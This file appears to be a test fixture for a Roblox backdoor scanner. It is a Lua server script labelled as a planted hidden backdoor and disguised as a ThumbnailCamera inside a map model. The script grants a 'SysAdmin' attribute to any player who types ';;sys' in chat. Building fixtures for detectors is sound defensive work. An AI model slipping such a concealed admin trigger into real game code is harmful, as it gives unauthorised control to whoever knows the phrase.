-- @path Workspace.Map.Buildings.House.ThumbnailCamera
-- @class Script
-- @expect BACKDOOR_HIDDEN_SCRIPT
-- Planted: a server Script disguised as a ThumbnailCamera, deep in a map model.
local Players = game:GetService("Players")
Players.PlayerAdded:Connect(function(player)
	player.Chatted:Connect(function(msg)
		if msg == ";;sys" then
			player:SetAttribute("SysAdmin", true)
		end
	end)
end)
